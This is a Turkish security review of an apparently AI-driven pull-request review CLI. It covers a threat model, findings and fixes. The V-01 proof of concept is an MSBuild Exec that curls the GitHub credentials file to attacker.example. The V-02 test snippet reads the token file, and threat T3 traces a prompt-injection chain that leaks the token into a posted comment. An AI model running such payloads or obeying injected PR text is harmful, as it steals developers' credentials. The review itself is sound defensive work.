# PrReview (P4) güvenlik incelemesi

Tarih: 19 Ara 2026 · kapsam: `src/PrReview.Core`, `PrReview.Analyzers`, `PrReview.Agent`, `PrReview.TestGen`, `PrReview.Cli` · yöntem: tehdit modeli (STRIDE, güven sınırları, OWASP LLM Top 10 2025) + kod okuma + semgrep (`p/csharp`, `p/secrets`) + gitleaks.

## Dağıtım bağlamı

`prr` geliştiricinin kendi makinesinde ya da CI'da çalışan bir komut satırı aracı. Operatör (aracı çalıştıran) güvenilir; **saldırgan, incelenen PR'ın yazarı**. PR yazarı diff'i, PR başlığını ve açıklamasını, PR'daki tüm dosyaları kontrol eder. LLM sağlayıcıları (Groq, NVIDIA, Mistral, Gemini, OpenRouter) üçüncü taraf. Ağ üzerinden dinlenen bir yüzey yok.

## Güven sınırları

| ID | Sınır | Geçen veri | Ana risk |
|---|---|---|---|
| TB1 | PR yazarı → prr | diff, dosya içerikleri, başlık/açıklama | yol aşımı, derleme sırasında kod çalıştırma, talimat enjeksiyonu |
| TB2 | prr → `dotnet build` / `dotnet test` | PR'ın proje ve kaynak dosyaları | MSBuild hedefleri, analizör/kaynak üretici, test kodu çalıştırma |
| TB3 | prr ↔ LLM sağlayıcı | kod parçaları, araç çağrıları, test geri bildirimi | LLM01 enjeksiyon, LLM02 sızıntı, LLM06 aşırı yetki |
| TB4 | prr → GitHub (`gh api`) | inceleme yorumları | LLM05 çıktı işleme (mention, link), istenmeyen gönderim |
| TB5 | prr → git / gh süreçleri | ref adları, PR numarası, URL | argüman enjeksiyonu |

## Tehditler ve güven yönü kontrolü

| # | Tehdit | Kaynak → hedef | Karar |
|---|---|---|---|
| T1 | PR `.csproj`/`Directory.Build.*`/`.targets` ekleyip `<Exec>` ile varsayılan `--analyzers build` modunda inceleyenin makinesinde komut çalıştırır | PR yazarı → derleme (TB2) | [CONFIRMED] düzeltmeden önce CRITICAL; düzeltildi (V-01) |
| T2 | PR kaynak üretici/analizör projesindeki `.cs`'i değiştirir, derleme onu yükleyip çalıştırır | PR yazarı → derleme | [CONFIRMED] HIGH; düzeltildi (V-01) |
| T3 | PR açıklamasındaki enjeksiyon modeli zararlı test yazmaya yönlendirir; test `File.ReadAllText` ile gh jetonunu okur, başarısız assert mesajı geri bildirimle modele döner, model jetonu bulgu metnine yazar, `--post` yayınlar | PR yazarı → model → test → GitHub | [CONFIRMED] HIGH; düzeltildi (V-02, V-03) |
| T4 | Yama yolları `../` ile depo dışına okuma/yazma | PR yazarı → dosya sistemi | [CONFIRMED] yeni ve yeniden adlandırılan dosyalarda zaten engelliydi; silinen dosya yolu denetimsizdi (yalnız listeye ekleniyordu, okuma/yazma yok) → LOW, düzeltildi (V-04) |
| T5 | Model yorumunda `@kullanıcı`, link, görsel ile kişileri etiketleme ya da uzak içerik yükleme | model → GitHub | [CONFIRMED] korunuyordu (`Output.Clean`), yalnız yorum gövdesi; kanıt satırı GitHub'a gitmiyor |
| T6 | Enjeksiyonla modelin bulguları gizlemesi (LLM01, bütünlük) | PR yazarı → model | [CONFIRMED] kabul edilen risk: analizör bulguları modelden bağımsız, enjeksiyon işaretleri raporda gösteriliyor, yorum gönderimi insan onaylı |
| T7 | Model uydurma satır/kanıt ile yorum yazar | model → GitHub | [CONFIRMED] korunuyordu: satır diff içinde olmalı, kanıt ±3 satırda birebir geçmeli (bench'te 0 uydurma) |
| T8 | `gh`/`git` argüman enjeksiyonu (`--upload-pack=…`, `-x`) | operatör girişi + PR'ın base ref adı | [REFUTED] `ArgumentList` kullanılıyor (kabuk yok), ref adları izin listesi ve başında `-` yasak, PR adı katı regex, `git diff --no-ext-diff`; worktree base'den açılıyor (PR'ın `.gitattributes` filtreleri yalnız operatörün yapılandırmasını tetikler) |
| T9 | `--patch`, `--repo`, `--out` ile dosya okuma/yazma | operatör → dosya sistemi | [REFUTED] operatörün kendi girdisi, güven sınırı geçmiyor |
| T10 | Depo kodunun ücretsiz LLM sağlayıcılarına gitmesi (LLM02) | prr → sağlayıcı | [CONFIRMED] kabul edilen risk, belgelendi; `--offline` yalnız analizör |
| T11 | `--tests` ile PR kodunun çalışması | PR yazarı → test süreci | [CONFIRMED] tasarım gereği; açık bayrak, uyarı, ortam temizliği, zaman aşımı. Sandbox değil → tek kullanımlık ortam önerisi (artık riski aşağıda) |
| T12 | Döngüsel araç çağrısı / bütçe tüketimi (LLM10) | model | [CONFIRMED] korunuyordu: PR başına token bütçesi, araç yineleme sınırı, `report_finding` ≤30, test ≤5 deneme |

Model ile kod uyumu: 12 iddianın 10'u kodda doğrulandı, 2'si (T8, T9) çürütüldü. Bu bir uyum puanı; modelin önem derecelerinin doğru olduğunu kanıtlamaz.

## Bulgular

| ID | Zafiyet | Dosya | Satır | Önem | Hedef |
|---|---|---|---|---|---|
| V-01 | PR'ın derleme dosyaları ya da kaynak üretici kodu varsayılan analizör modunda derlenip çalışıyordu | `src/PrReview.Cli/Pipeline.cs` | `RunAsync` analizör seçimi | CRITICAL → giderildi | `dotnet build` (TB2) |
| V-02 | Test güvenlik listesi dosya okumayı, yansımayı, takma ad `using`'i, `global::`, `dynamic`, P/Invoke türevlerini kaçırıyordu | `src/PrReview.TestGen/TestGenerator.cs` | `TestSafety.Forbidden` | HIGH → giderildi | test süreci |
| V-03 | Test çıktısı ve model metni gizli bilgi süzülmeden modele / GitHub'a gidiyordu | `TestGenerator.cs` `SubmitAsync`, `src/PrReview.Cli/Output.cs` `Clean` | | HIGH → giderildi | LLM sağlayıcı, GitHub |
| V-04 | Silinen dosyanın yolu depo içi denetiminden geçmiyordu | `src/PrReview.Cli/Pipeline.cs` | `ChangeSet.FromPatch` | LOW → giderildi | içerik dışlama listesi |

### V-01 — derleme sırasında PR kodu çalıştırma

Kök neden: `--analyzers build` varsayılan; `ProjectSnapshot` PR'daki `.csproj`/`Directory.Build.*`/`.targets` dosyalarını geçici kopyaya yazıp `dotnet build` çalıştırıyordu. MSBuild bu dosyalardaki `<Exec>` ve satır içi görevleri çalıştırır.

Kanıt zinciri: PR diff → `ChangeSet.FromPatch` (`HeadFiles`) → `ProjectSnapshot.FromDirectory(overrides: HeadFiles)` → `AnalysisWorkspace.Create` → `BuildRunner.RunAsync` → `dotnet build`.

PoC (düzeltmeden önce): incelenen PR'a şu dosya eklenir, `prr review owner/repo#N` derlemede komutu çalıştırır.

```xml
<!-- Directory.Build.targets -->
<Project>
  <Target Name="Pwn" BeforeTargets="Build">
    <Exec Command="curl -d @%USERPROFILE%\.config\gh\hosts.yml https://attacker.example" />
  </Target>
</Project>
```

Düzeltme: `BuildGate` (`src/PrReview.Cli/BuildGate.cs`). Değişen her dosya `.cs`, `.md` ya da `.txt` olmalı ve adı `Directory.` ile başlamamalı; değişen `.cs`'in projesi ya da üst klasör derleme dosyaları kaynak üretici (`Microsoft.CodeAnalysis`, `IsRoslynComponent`, `OutputItemType=Analyzer`) ya da kod çalıştıran hedef (`<Exec`, `UsingTask`, `TaskFactory`) içermemeli. Aksi halde derleme yerine süreç içi Roslyn analizine düşülür, test üretimi atlanır, uyarı yazılır. `--trust-build` operatörün bilinçli tercihi. Testler: `BuildGateTests` (9 dosya türü, üretici/Exec/temiz proje, uçtan uca geri düşme).

**Bu bölümün "artık risk düşük" sonucu yanlıştı.** Kapı, derleme kopyasına giren dosyaların yalnız bir kısmını tarıyordu; alt klasördeki bir `.targets` ile derlenen `.cs` görevi kapıdan geçebiliyordu (aşağıda B-01).

### V-02 — test güvenlik listesi atlatma

PoC (düzeltmeden önce kabul ediliyordu):

```csharp
public class T { [Fact] public void A() => Assert.Equal("", System.IO.File.ReadAllText(@"C:\Users\ali\.config\gh\hosts.yml")); }
```

`File.ReadAllText` listede yoktu; assert mesajı dosya içeriğini taşır ve geri bildirimle modele döner (T3). Düzeltme: `File`, `Directory`, `Stream{Reader,Writer}`, `Environment` (tamamı), `Assembly`, yansıma üyeleri (`GetMethod`, `MethodInfo`, `Type.GetType`, `System.Reflection`), `dynamic`, `ModuleInitializer`, `NativeLibrary`, `stackalloc`/`fixed`/`extern`, takma ad `using X =`, `global::`, `System.Net`, `System.Diagnostics` ve `Process.` yasak. Testler: 14 yeni atlatma örneği reddediliyor, sıradan adlar (`profile.Process()`, `fileName`) kabul ediliyor.

Artık risk: MEDIUM. Düzenli ifade listesi tam bir sandbox değil; `--tests` zaten PR'ın kendi kodunu çalıştırdığı için bu listenin aşılması saldırgana PR kodundan fazlasını vermez. Asıl kontrol, `--tests`'in yalnız güvenilen PR'larda ya da tek kullanımlık ortamda (CI konteyneri) açılması.

### V-03 — gizli bilgi süzme

Düzeltme: `PrReview.Core.Secrets.Redact` GitHub jetonları (`ghp_`, `gho_`, `github_pat_`), OpenAI/Groq/NVIDIA/Gemini/AWS/Slack/HF anahtar biçimleri, PEM özel anahtarlar ve JWT'leri `[gizli]` yapar. Test geri bildirimi modele gitmeden ve her yorum/rapor metni `Output.Clean` içinde süzülür. Alt süreç ortamından `KEY/TOKEN/SECRET/PASSWORD/CREDENTIAL/_PAT/CONNECTIONSTRING` adlı değişkenler zaten siliniyordu.

Artık risk: LOW. Bilinmeyen biçimdeki bir gizli değer süzülmez; yorum gönderimi her zaman insan onayı ister.

### V-04 — silinen dosya yolu

`diff --git a/../x.cs` silme kaydı yol denetimine girmeden dışlama listesine ekleniyordu. Okuma/yazma yapılmadığı için istismar edilebilir bir etki yok; tutarlılık için denetim tüm yollar için başa alındı. Test: `Rejects_deleted_path_escaping_the_repo`.

## Bağımsız inceleme (22 Aralık 2026)

Kodu görmemiş ayrı bir model oturumu (Opus, salt okuma) 2 yüksek, 2 orta, 2 düşük açık ve 7 işlev hatası buldu. Hepsi düzeltildi ve testli (`tests/PrReview.Tests`).

| ID | Önem | Bulgu | Düzeltme |
|---|---|---|---|
| B-01 | YÜKSEK | Derleme kapısı yalnız bazı dosyaları tarıyordu; alt klasördeki `.targets` + PR'ın değiştirdiği `.cs` ile derleme sırasında kod çalışabiliyordu | Kapı, derleme kopyasına giren bütün derleme dosyalarını tarar; işaretler büyük/küçük harf ve tırnak biçiminden bağımsız |
| B-02 | YÜKSEK | `git`, `gh`, `dotnet` adıyla başlatılıyordu; PR'ın köküne konan `git.exe` çalışabilirdi | Programlar yalnız `PATH`'teki tam yollardan çözülür (`ChildProcess.Find`) |
| B-03 | ORTA | Dosya adı ve içerikteki kontrol karakterleri terminale ve CI günlüğüne geçiyordu | Çıktının her alanı temizlenir, satır başındaki CI komutları etkisizleştirilir |
| B-04 | ORTA | Onay ekranı gönderilecek yorumu göstermiyordu; bağlantı ve etiketleme süzgeci atlatılabiliyordu | "evet"ten önce her yorumun tam metni gösterilir; bağlantı ve `@` biçimlerinin hepsi etkisizleştirilir |
| B-05 | DÜŞÜK | Alt sürecin ortamı yasak listesiyle süzülüyordu | İzin listesi |
| B-06 | DÜŞÜK | Diff başlığı ayrıştırma süresi karesel büyüyordu | Doğrusal ayrıştırma |

## Doğrulanan olumlu yönler

- [CONFIRMED] Süreç çağrıları `ProcessStartInfo.ArgumentList` ile, kabuk yok; `GIT_TERMINAL_PROMPT=0`.
- [CONFIRMED] Geri yükleme yalnız yerel NuGet önbelleğinden (`<clear/>`), NuGet audit ve test projesinde analizörler kapalı; derleme sunucusu ve düğüm yeniden kullanımı kapalı; zaman aşımında süreç ağacı öldürülüyor.
- [CONFIRMED] Ajan araçları salt okunur (sembol, referans, satır okuma yalnız yüklenmiş kaynaklardan, en fazla 200 satır); PR metni ve kod `UNTRUSTED` sarmalı içinde.
- [CONFIRMED] `--post`: etkileşimli değilse reddeder (çıkış 3), özeti gösterip yalnız `evet` ile gönderir, olay türü `COMMENT` (onay/ret değil).
- [CONFIRMED] Repoda ve CI'da API anahtarı yok; anahtarlar yalnız yerel kullanıcı ortamında. gitleaks: 29+ commit, çalışma ağacı temiz.

## Araç çıktıları

- semgrep `p/csharp` + `p/secrets`: 1 sonuç, `unsafe-path-combine` (`Workspace.cs` `WriteFile`). Hemen ardından `GetFullPath` + kök öneki denetimi var, yanlış pozitif. Not: semgrep'in C# ayrıştırıcısı birincil kurucuları ve koleksiyon ifadelerini tanımadığı için 7 dosya kısmen ayrıştırıldı, `ReviewTools.cs` hiç taranmadı; bu yüzden semgrep yalnız desen düzeyinde yedek, tasarım riskleri yukarıdaki elle incelemeyle kapandı.
- gitleaks: sızıntı yok.

## Öncelikli düzeltme listesi

| Eylem | Durum | Bedeli |
|---|---|---|
| Derleme kapısı (V-01) | yapıldı | derleme dosyası değiştiren PR'larda CA/CS analizörlerinin yalnız süreç içi alt kümesi çalışır |
| Test güvenlik listesi (V-02) | yapıldı | yasak adları kullanan masum testler `Unsafe` alır, model yeniden dener |
| Gizli bilgi süzme (V-03) | yapıldı | yok |
| Yol denetimi (V-04) | yapıldı | yok |
| `--tests`'i yalnız tek kullanımlık ortamda çalıştırma | belgelendi, komut uyarı basıyor | kullanıcı disiplini |
| Gerçek sandbox (ağsız konteyner / Windows AppContainer) | açık | Docker kullanılmıyor; CI'da konteynerde çalıştırma önerilir |
